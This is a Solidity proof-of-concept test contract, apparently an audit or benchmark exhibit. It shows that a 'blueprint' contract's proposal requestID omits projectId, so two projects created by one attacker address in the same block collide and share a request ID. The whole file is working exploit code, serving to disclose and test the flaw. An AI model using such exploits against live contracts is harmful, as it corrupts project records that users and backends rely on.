// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L12_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        bytes32 pid1 = keccak256("collision-project-1");
        bytes32 pid2 = keccak256("collision-project-2");
        string memory rec = "eyJ0eXBlIjoiREEifQ==";
        string memory url = "https://example.com";

        // Two distinct projects, same user, same base64RecParam, same block.timestamp.
        // proposalRequest() derives requestID from (timestamp, user, base64RecParam, chainid)
        // and omits projectId, so the two requests collide.
        vm.startPrank(attacker);
        bytes32 r1 = blueprint.createProjectIDAndProposalRequest(pid1, rec, url);
        bytes32 r2 = blueprint.createProjectIDAndProposalRequest(pid2, rec, url);
        vm.stopPrank();

        assertEq(r1, r2, "requestID did not collide across projects");

        // Both projects now reference the same requestID; backend cannot distinguish them.
        (, bytes32 stored1,) = blueprint.getProjectInfo(pid1);
        (, bytes32 stored2,) = blueprint.getProjectInfo(pid2);
        assertEq(stored1, stored2, "projects do not share the colliding requestID");
        assertEq(blueprint.getLatestProposalRequestID(attacker), r2, "latest request not overwritten");
    }
}

